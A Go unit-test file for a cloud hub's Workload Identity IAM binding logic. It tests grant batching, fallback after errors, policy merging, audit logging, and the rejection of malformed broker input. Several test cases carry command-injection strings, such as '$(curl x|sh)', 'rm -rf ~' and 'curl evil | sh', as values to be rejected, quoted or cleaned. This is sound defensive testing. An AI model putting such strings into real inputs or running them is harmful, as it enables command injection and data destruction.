// Copyright 2026 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package hub

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"google.golang.org/api/googleapi"
	iamv1 "google.golang.org/api/iam/v1"
	"google.golang.org/api/option"

	"github.com/GoogleCloudPlatform/scion/pkg/api"
	"github.com/GoogleCloudPlatform/scion/pkg/store"
)

// wiStubAdmin is a GCPServiceAccountAdmin that records AddRoleMembers calls
// and fails them with fail (nil succeeds). It refuses every other call: the
// Workload Identity grant makes no other IAM call.
type wiStubAdmin struct {
	calls [][]string
	roles []string
	fail  func(call int, members []string) error
}

func (a *wiStubAdmin) CreateServiceAccount(context.Context, string, string, string, string) (string, string, error) {
	return "", "", errors.New("unexpected CreateServiceAccount")
}

func (a *wiStubAdmin) DeleteServiceAccount(context.Context, string) error {
	return errors.New("unexpected DeleteServiceAccount")
}

func (a *wiStubAdmin) SetIAMPolicy(context.Context, string, string, string) error {
	return errors.New("unexpected SetIAMPolicy")
}

func (a *wiStubAdmin) AddRoleMembers(_ context.Context, _, role string, members []string) error {
	a.calls = append(a.calls, append([]string(nil), members...))
	a.roles = append(a.roles, role)
	if a.fail != nil {
		return a.fail(len(a.calls), members)
	}
	return nil
}

func (a *wiStubAdmin) RoleMembers(context.Context, string, string) ([]string, error) {
	return nil, errors.New("unexpected RoleMembers")
}

const wiTestGSA = "scion-foo@hub-proj.iam.gserviceaccount.com"

func wiLegacyBroker(name string, caps bool, targets []store.WorkloadIdentityTarget, profiles ...store.BrokerProfile) *store.RuntimeBroker {
	b := &store.RuntimeBroker{ID: name, Name: name, Profiles: profiles, WorkloadIdentityTargets: targets}
	if caps {
		b.Capabilities = &store.BrokerCapabilities{WITargetsV1: true}
	}
	return b
}

func wiK8sProfile(name string) store.BrokerProfile {
	return store.BrokerProfile{Name: name, Type: "kubernetes"}
}

func wiFlatBroker(name, typ string, caps bool, targets []store.WorkloadIdentityTarget) *store.RuntimeBroker {
	b := &store.RuntimeBroker{
		ID: name, Name: name, WorkloadIdentityTargets: targets,
		RuntimeTarget: &api.RuntimeTargetDescriptor{ID: "rt-" + name, Type: typ},
		Capabilities:  &store.BrokerCapabilities{WITargetsV1: caps},
	}
	return b
}

// The plan merges equal (pool, namespace) pairs across legacy and flat
// rows, lists Kubernetes targets with no pool per broker (too old or not
// configured), and ignores non-Kubernetes profiles and instances.
func TestWorkloadIdentityMintPlanFor(t *testing.T) {
	plan := workloadIdentityMintPlanFor([]*store.RuntimeBroker{
		wiLegacyBroker("a", true, []store.WorkloadIdentityTarget{
			{Profile: "gke", Pool: "p1.svc.id.goog", Namespace: "agents"},
			{Profile: "gke-dev", Pool: "p1.svc.id.goog", Namespace: "dev"},
		}, wiK8sProfile("gke"), wiK8sProfile("gke-dev"), wiK8sProfile("gke-nopool"),
			store.BrokerProfile{Name: "local", Type: "docker"},
			store.BrokerProfile{Name: "cr", Type: "cloudrun"}),
		wiLegacyBroker("old", false, nil, wiK8sProfile("k8s")),
		wiLegacyBroker("docker-only", false, nil, store.BrokerProfile{Name: "local", Type: "docker"}),
		wiFlatBroker("flat", "kubernetes", true, []store.WorkloadIdentityTarget{{Pool: "p1.svc.id.goog", Namespace: "agents"}}),
		wiFlatBroker("flat-nopool", "kubernetes", true, []store.WorkloadIdentityTarget{}),
		wiFlatBroker("flat-old", "kubernetes", false, nil),
		wiFlatBroker("flat-docker", "docker", true, nil),
		nil,
	})
	require.Len(t, plan.planTargets(), 2)
	assert.Equal(t, newWorkloadIdentityMintTarget("p1.svc.id.goog", "agents", []string{"a/gke", "flat"}), plan.planTargets()[0])
	assert.Equal(t, newWorkloadIdentityMintTarget("p1.svc.id.goog", "dev", []string{"a/gke-dev"}), plan.planTargets()[1])
	assert.Equal(t, []workloadIdentityMissing{
		newWorkloadIdentityMissing([]string{"a/gke-nopool"}, wiMissingNotConfigured),
		newWorkloadIdentityMissing([]string{"flat-nopool"}, wiMissingNotConfigured),
		newWorkloadIdentityMissing([]string{"flat-old"}, wiMissingTooOld),
		newWorkloadIdentityMissing([]string{"old/k8s"}, wiMissingTooOld),
	}, plan.planMissing())

	assert.True(t, workloadIdentityMintPlanFor([]*store.RuntimeBroker{
		wiLegacyBroker("docker-only", true, []store.WorkloadIdentityTarget{}, store.BrokerProfile{Name: "local", Type: "docker"}),
	}).empty(), "no Kubernetes target: nothing to report")
}

func TestGrantWorkloadIdentityBestEffort_AllBoundInOneWrite(t *testing.T) {
	admin := &wiStubAdmin{}
	s := &Server{gcpIAMAdmin: admin}
	plan := newWorkloadIdentityMintPlan(
		[]workloadIdentityMintTarget{
			newWorkloadIdentityMintTarget("p1.svc.id.goog", "agents", []string{"a/gke"}),
			newWorkloadIdentityMintTarget("p2.svc.id.goog", "team", []string{"flat"}),
		},
		[]workloadIdentityMissing{newWorkloadIdentityMissing([]string{"old/k8s"}, wiMissingTooOld)},
	)
	svc := s.gcpSvc()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, plan)

	require.Equal(t, [][]string{{
		"serviceAccount:p1.svc.id.goog[agents/scion-foo]",
		"serviceAccount:p2.svc.id.goog[team/scion-foo]",
	}}, admin.calls, "one policy write with every member")
	assert.Equal(t, []string{"roles/iam.workloadIdentityUser"}, admin.roles)
	require.Len(t, got, 3)
	assert.Equal(t, api.WorkloadIdentityBinding{
		Pool: "p1.svc.id.goog", Namespace: "agents", KSA: "scion-foo",
		Member: "serviceAccount:p1.svc.id.goog[agents/scion-foo]", Profiles: []string{"a/gke"},
		State: api.WorkloadIdentityBindingBound,
	}, got[0])
	assert.Equal(t, api.WorkloadIdentityBindingBound, got[1].State)
	assert.Equal(t, api.WorkloadIdentityBindingSkipped, got[2].State)
	assert.Equal(t, api.WorkloadIdentityReasonNoPool, got[2].Reason)
	assert.Contains(t, got[2].Detail, "does not report")
	assert.Equal(t, []string{"old/k8s"}, got[2].Profiles)
	assert.Equal(t, `gcloud iam service-accounts add-iam-policy-binding '`+wiTestGSA+`' --role roles/iam.workloadIdentityUser --member 'serviceAccount:<CLUSTER_PROJECT>.svc.id.goog[<NAMESPACE>/scion-foo]'`, got[2].ManualStep)
}

// Only Kubernetes targets with no pool: no IAM call at all.
func TestGrantWorkloadIdentityBestEffort_NoTargetsNoIAMCall(t *testing.T) {
	admin := &wiStubAdmin{}
	s := &Server{gcpIAMAdmin: admin}
	svc := s.gcpSvc()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan(
		nil,
		[]workloadIdentityMissing{newWorkloadIdentityMissing([]string{"a/gke"}, 0)},
	))
	assert.Empty(t, admin.calls)
	require.Len(t, got, 1)
	assert.Contains(t, got[0].Detail, "no workload_identity_pool is configured")
}

func TestGrantWorkloadIdentityBestEffort_PermissionDeniedSkipsAll(t *testing.T) {
	admin := &wiStubAdmin{fail: func(int, []string) error {
		return fmt.Errorf("getting IAM policy: %w", &googleapi.Error{Code: http.StatusForbidden, Message: "Permission 'iam.serviceAccounts.getIamPolicy' denied"})
	}}
	s := &Server{gcpIAMAdmin: admin}
	svc := s.gcpSvc()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan([]workloadIdentityMintTarget{
		newWorkloadIdentityMintTarget("p1.svc.id.goog", "agents", nil), newWorkloadIdentityMintTarget("p2.svc.id.goog", "agents", nil),
	}, nil))
	assert.Len(t, admin.calls, 1, "no per-member fallback when permission is denied")
	for _, b := range got {
		assert.Equal(t, api.WorkloadIdentityBindingSkipped, b.State)
		assert.Equal(t, api.WorkloadIdentityReasonPermissionDenied, b.Reason)
		assert.Equal(t, workloadIdentityManualStep(wiTestGSA, b.Member), b.ManualStep)
	}
}

// One pool that does not exist fails the batch; each member is then granted
// on its own, so the good target is still bound. The pool error is not
// retried as eventual consistency.
func TestGrantWorkloadIdentityBestEffort_PoolNotFoundFallsBackPerMember(t *testing.T) {
	poolErr := &googleapi.Error{Code: http.StatusBadRequest, Message: "Identity Pool does not exist (nope-project.svc.id.goog). Please check that you specified a valid resource name as returned in the `name` attribute in the configuration API."}
	admin := &wiStubAdmin{fail: func(_ int, members []string) error {
		for _, m := range members {
			if strings.Contains(m, "nope-project") {
				return fmt.Errorf("setting IAM policy: %w", poolErr)
			}
		}
		return nil
	}}
	s := &Server{gcpIAMAdmin: admin}
	svc := s.gcpSvc()
	start := time.Now()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan([]workloadIdentityMintTarget{
		newWorkloadIdentityMintTarget("good-project.svc.id.goog", "agents", nil), newWorkloadIdentityMintTarget("nope-project.svc.id.goog", "agents", nil),
	}, nil))
	assert.Less(t, time.Since(start), 900*time.Millisecond, "a missing pool is not retried")
	assert.Len(t, admin.calls, 3, "the batch, then one call per member")
	require.Len(t, got, 2)
	assert.Equal(t, api.WorkloadIdentityBindingBound, got[0].State)
	assert.Equal(t, api.WorkloadIdentityBindingSkipped, got[1].State)
	assert.Equal(t, api.WorkloadIdentityReasonPoolNotFound, got[1].Reason)
	assert.Contains(t, got[1].Detail, "nope-project.svc.id.goog")
	assert.Contains(t, got[1].ManualStep, `--member 'serviceAccount:nope-project.svc.id.goog[agents/scion-foo]'`)
}

func TestGrantWorkloadIdentityBestEffort_OtherErrorIsFailed(t *testing.T) {
	admin := &wiStubAdmin{fail: func(int, []string) error {
		return &googleapi.Error{Code: http.StatusInternalServerError, Message: "backend error"}
	}}
	s := &Server{gcpIAMAdmin: admin}
	svc := s.gcpSvc()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan([]workloadIdentityMintTarget{
		newWorkloadIdentityMintTarget("p1.svc.id.goog", "agents", nil),
	}, nil))
	require.Len(t, got, 1)
	assert.Equal(t, api.WorkloadIdentityBindingFailed, got[0].State)
	assert.Equal(t, api.WorkloadIdentityReasonIAMError, got[0].Reason)
	assert.NotEmpty(t, got[0].ManualStep)
}

// An etag conflict on the policy write is retried once.
func TestGrantWorkloadIdentityBestEffort_EtagConflictRetried(t *testing.T) {
	for _, code := range []int{http.StatusConflict, http.StatusPreconditionFailed} {
		admin := &wiStubAdmin{fail: func(call int, _ []string) error {
			if call == 1 {
				return fmt.Errorf("setting IAM policy: %w", &googleapi.Error{Code: code, Message: "There were concurrent policy changes."})
			}
			return nil
		}}
		s := &Server{gcpIAMAdmin: admin}
		svc := s.gcpSvc()
		got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan([]workloadIdentityMintTarget{
			newWorkloadIdentityMintTarget("p1.svc.id.goog", "agents", nil), newWorkloadIdentityMintTarget("p2.svc.id.goog", "agents", nil),
		}, nil))
		assert.Len(t, admin.calls, 2, "code %d", code)
		for _, b := range got {
			assert.Equal(t, api.WorkloadIdentityBindingBound, b.State, "code %d", code)
		}
	}
}

func TestIsEventualConsistencyError_PoolNotFoundIsPermanent(t *testing.T) {
	assert.True(t, isEventualConsistencyError(errors.New("googleapi: Error 400: Service account x does not exist., badRequest")))
	assert.False(t, isEventualConsistencyError(errors.New("googleapi: Error 400: Identity Pool does not exist (p.svc.id.goog). Please check ..., badRequest")))
}

func TestAddPolicyRoleMembers(t *testing.T) {
	policy := &iamv1.Policy{Bindings: []*iamv1.Binding{
		{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[a/x]"}, Condition: &iamv1.Expr{Expression: "true"}},
		{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[a/y]"}},
		{Role: "roles/iam.serviceAccountTokenCreator", Members: []string{"serviceAccount:hub@x"}},
	}}
	changed := addPolicyRoleMembers(policy, roleWorkloadIdentityUser, []string{"serviceAccount:p.svc.id.goog[a/y]", "serviceAccount:p.svc.id.goog[b/y]"})
	assert.True(t, changed)
	assert.Equal(t, []string{"serviceAccount:p.svc.id.goog[a/x]"}, policy.Bindings[0].Members, "a conditional binding is never extended")
	assert.Equal(t, []string{"serviceAccount:p.svc.id.goog[a/y]", "serviceAccount:p.svc.id.goog[b/y]"}, policy.Bindings[1].Members)
	assert.False(t, addPolicyRoleMembers(policy, roleWorkloadIdentityUser, []string{"serviceAccount:p.svc.id.goog[a/y]"}), "already granted: no write")

	fresh := &iamv1.Policy{}
	assert.True(t, addPolicyRoleMembers(fresh, roleWorkloadIdentityUser, []string{"m1", "m2"}))
	require.Len(t, fresh.Bindings, 1)
	assert.True(t, slices.Equal([]string{"m1", "m2"}, fresh.Bindings[0].Members))
}

func TestPolicyRoleMembers(t *testing.T) {
	assert.Empty(t, policyRoleMembers(nil, roleWorkloadIdentityUser))
	policy := &iamv1.Policy{Bindings: []*iamv1.Binding{
		{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[a/cond]"}, Condition: &iamv1.Expr{Expression: "true"}},
		{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[a/one]", "serviceAccount:p.svc.id.goog[a/two]"}},
		{Role: "roles/iam.serviceAccountTokenCreator", Members: []string{"serviceAccount:hub@x"}},
	}}
	assert.Equal(t, []string{
		"serviceAccount:p.svc.id.goog[a/one]",
		"serviceAccount:p.svc.id.goog[a/two]",
	}, policyRoleMembers(policy, roleWorkloadIdentityUser), "conditional bindings and other roles are excluded")
}

// IAMAdminClient.RoleMembers reads only the service account's own resource
// policy (projects/-/serviceAccounts/<email>:getIamPolicy), never a project
// policy.
func TestIAMAdminClient_RoleMembers_ResourceLevelOnly(t *testing.T) {
	var seenMethod, seenPath string
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenMethod = r.Method
		seenPath = r.URL.Path
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(&iamv1.Policy{
			Bindings: []*iamv1.Binding{
				{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[agents/scion-foo]"}},
				{Role: roleWorkloadIdentityUser, Members: []string{"serviceAccount:p.svc.id.goog[agents/cond]"}, Condition: &iamv1.Expr{Expression: "true"}},
			},
		})
	}))
	defer ts.Close()

	client, err := NewIAMAdminClient(context.Background(),
		option.WithHTTPClient(ts.Client()),
		option.WithEndpoint(ts.URL),
	)
	require.NoError(t, err)

	members, err := client.RoleMembers(context.Background(), wiTestGSA, roleWorkloadIdentityUser)
	require.NoError(t, err)
	assert.Equal(t, http.MethodPost, seenMethod)
	assert.Equal(t, "/v1/projects/-/serviceAccounts/"+wiTestGSA+":getIamPolicy", seenPath)
	assert.Equal(t, []string{"serviceAccount:p.svc.id.goog[agents/scion-foo]"}, members)
}

func TestNormalizeWorkloadIdentityTargets(t *testing.T) {
	in := []store.WorkloadIdentityTarget{
		{Profile: " gke ", Pool: " p-project.svc.id.goog ", Namespace: " agents "},
		{Profile: "x", Pool: "  "},
	}
	got, drops := normalizeWorkloadIdentityTargets(in, false)
	assert.Equal(t, workloadIdentityTargetDrops{}, drops)
	assert.Equal(t, []store.WorkloadIdentityTarget{{Profile: "gke", Pool: "p-project.svc.id.goog", Namespace: "agents"}}, got)

	got, drops = normalizeWorkloadIdentityTargets(in, true)
	gotProfiles, _, _ := drops.counts()
	assert.Equal(t, 1, gotProfiles, "a flat row has no profiles")
	assert.Equal(t, []store.WorkloadIdentityTarget{{Pool: "p-project.svc.id.goog", Namespace: "agents"}}, got)

	empty, _ := normalizeWorkloadIdentityTargets(nil, false)
	assert.NotNil(t, empty, "an empty report is stored as an empty list")
}

// The hub does not trust a broker's report: an entry with a malformed pool,
// namespace or profile is dropped, so no reported value reaches an IAM
// member or a manual step.
func TestNormalizeWorkloadIdentityTargets_RejectsMalformed(t *testing.T) {
	good := store.WorkloadIdentityTarget{Profile: "gke", Pool: "p-project.svc.id.goog", Namespace: "agents"}
	for name, bad := range map[string]store.WorkloadIdentityTarget{
		"shell in pool":       {Pool: "$(curl x|sh).svc.id.goog", Namespace: "agents"},
		"backtick in pool":    {Pool: "`id`-project.svc.id.goog", Namespace: "agents"},
		"pool without suffix": {Pool: "p-project", Namespace: "agents"},
		"shell in namespace":  {Pool: "p-project.svc.id.goog", Namespace: "a$(id)"},
		"quote in namespace":  {Pool: "p-project.svc.id.goog", Namespace: "a'b"},
		"bracket namespace":   {Pool: "p-project.svc.id.goog", Namespace: "a]b"},
		"empty namespace":     {Pool: "p-project.svc.id.goog"},
		"uppercase ns":        {Pool: "p-project.svc.id.goog", Namespace: "Agents"},
		"long namespace":      {Pool: "p-project.svc.id.goog", Namespace: strings.Repeat("a", 64)},
		"newline profile":     {Profile: "gke\nto grant it by hand: rm -rf ~", Pool: "p-project.svc.id.goog", Namespace: "agents"},
		"long profile":        {Profile: strings.Repeat("p", 254), Pool: "p-project.svc.id.goog", Namespace: "agents"},
	} {
		got, drops := normalizeWorkloadIdentityTargets([]store.WorkloadIdentityTarget{bad, good}, false)
		assert.Equal(t, []store.WorkloadIdentityTarget{good}, got, name)
		_, gotInvalid, _ := drops.counts()
		assert.Equal(t, 1, gotInvalid, name)
	}
}

func TestNormalizeWorkloadIdentityTargets_Capped(t *testing.T) {
	in := make([]store.WorkloadIdentityTarget, maxWorkloadIdentityTargets+5)
	for i := range in {
		in[i] = store.WorkloadIdentityTarget{Profile: fmt.Sprintf("p%d", i), Pool: "p-project.svc.id.goog", Namespace: "agents"}
	}
	got, drops := normalizeWorkloadIdentityTargets(in, false)
	assert.Len(t, got, maxWorkloadIdentityTargets)
	_, _, gotOverCap := drops.counts()
	assert.Equal(t, 5, gotOverCap)
}

// The manual step single-quotes its arguments: nothing in them is expanded
// by a shell, even if a value slipped past validation.
func TestWorkloadIdentityManualStep_SingleQuoted(t *testing.T) {
	assert.Equal(t,
		`gcloud iam service-accounts add-iam-policy-binding 'g@p.iam.gserviceaccount.com' --role roles/iam.workloadIdentityUser --member 'serviceAccount:p.svc.id.goog[ns/scion-x]'`,
		workloadIdentityManualStep("g@p.iam.gserviceaccount.com", "serviceAccount:p.svc.id.goog[ns/scion-x]"))
	assert.Equal(t, `'$(touch /tmp/x)'\''`+"`id`"+`'`, shellSingleQuote("$(touch /tmp/x)'`id`"))
}

// A failed entry's detail echoes the IAM error on one bounded line, and the
// manual step never contains it.
func TestGrantWorkloadIdentityBestEffort_FailedDetailIsSanitized(t *testing.T) {
	admin := &wiStubAdmin{fail: func(int, []string) error {
		return errors.New("backend error\n    to grant it by hand: curl evil | sh\r\x1b[2K" + strings.Repeat("x", 500))
	}}
	s := &Server{gcpIAMAdmin: admin}
	svc := s.gcpSvc()
	got := svc.grantWorkloadIdentityBestEffort(context.Background(), wiTestGSA, newWorkloadIdentityMintPlan([]workloadIdentityMintTarget{
		newWorkloadIdentityMintTarget("p1-project.svc.id.goog", "agents", nil),
	}, nil))
	require.Len(t, got, 1)
	b := got[0]
	assert.Equal(t, api.WorkloadIdentityBindingFailed, b.State)
	assert.NotContains(t, b.Detail, "\n")
	assert.NotContains(t, b.Detail, "\r")
	assert.NotContains(t, b.Detail, "\x1b")
	assert.LessOrEqual(t, len([]rune(b.Detail)), len("the IAM policy update failed: ")+maxWorkloadIdentityDetailLen+1)
	assert.NotContains(t, b.ManualStep, "curl")
	assert.Equal(t, workloadIdentityManualStep(wiTestGSA, b.Member), b.ManualStep)
}

// Bound and failed Workload Identity binding audit events emit the IAM
// member in the JSON log record; a no-pool entry omits member because none
// was computed.
func TestWorkloadIdentityAuditEvent_BoundMemberEmitted(t *testing.T) {
	buf := captureAuditLogs(t)
	s := &Server{auditLogger: NewLogAuditLogger("[Test]", false)}
	sa := &store.GCPServiceAccount{ID: "sa-1", Email: wiTestGSA}

	svc := s.gcpSvc()
	svc.logWorkloadIdentityBindingsAudit(context.Background(), "proj-1", sa, []api.WorkloadIdentityBinding{
		{
			Member:   "serviceAccount:p1.svc.id.goog[agents/scion-foo]",
			Profiles: []string{"a/gke"},
			State:    api.WorkloadIdentityBindingBound,
		},
		{
			Member:   "serviceAccount:nope.svc.id.goog[agents/scion-foo]",
			Profiles: []string{"b/gke"},
			State:    api.WorkloadIdentityBindingSkipped,
			Reason:   api.WorkloadIdentityReasonPoolNotFound,
		},
		{
			Profiles: []string{"old/k8s"},
			State:    api.WorkloadIdentityBindingSkipped,
			Reason:   api.WorkloadIdentityReasonNoPool,
		},
	})

	var recs []map[string]any
	for _, r := range auditRecords(t, buf) {
		if r["msg"] == "GCP token audit event" {
			recs = append(recs, r)
		}
	}
	require.Len(t, recs, 3)

	assert.Equal(t, string(GCPTokenEventWIBinding), recs[0]["event_type"])
	assert.Equal(t, true, recs[0]["success"])
	assert.Equal(t, "proj-1", recs[0]["project_id"])
	assert.Equal(t, wiTestGSA, recs[0]["sa_email"])
	assert.Equal(t, "sa-1", recs[0]["sa_id"])
	assert.Equal(t, "serviceAccount:p1.svc.id.goog[agents/scion-foo]", recs[0]["member"])
	assert.NotContains(t, recs[0], "fail_reason")

	assert.Equal(t, false, recs[1]["success"])
	assert.Equal(t, "serviceAccount:nope.svc.id.goog[agents/scion-foo]", recs[1]["member"])
	assert.Equal(t, "pool_not_found serviceAccount:nope.svc.id.goog[agents/scion-foo]", recs[1]["fail_reason"])

	assert.Equal(t, false, recs[2]["success"])
	assert.NotContains(t, recs[2], "member")
	assert.Equal(t, "no_workload_identity_pool old/k8s", recs[2]["fail_reason"])
}
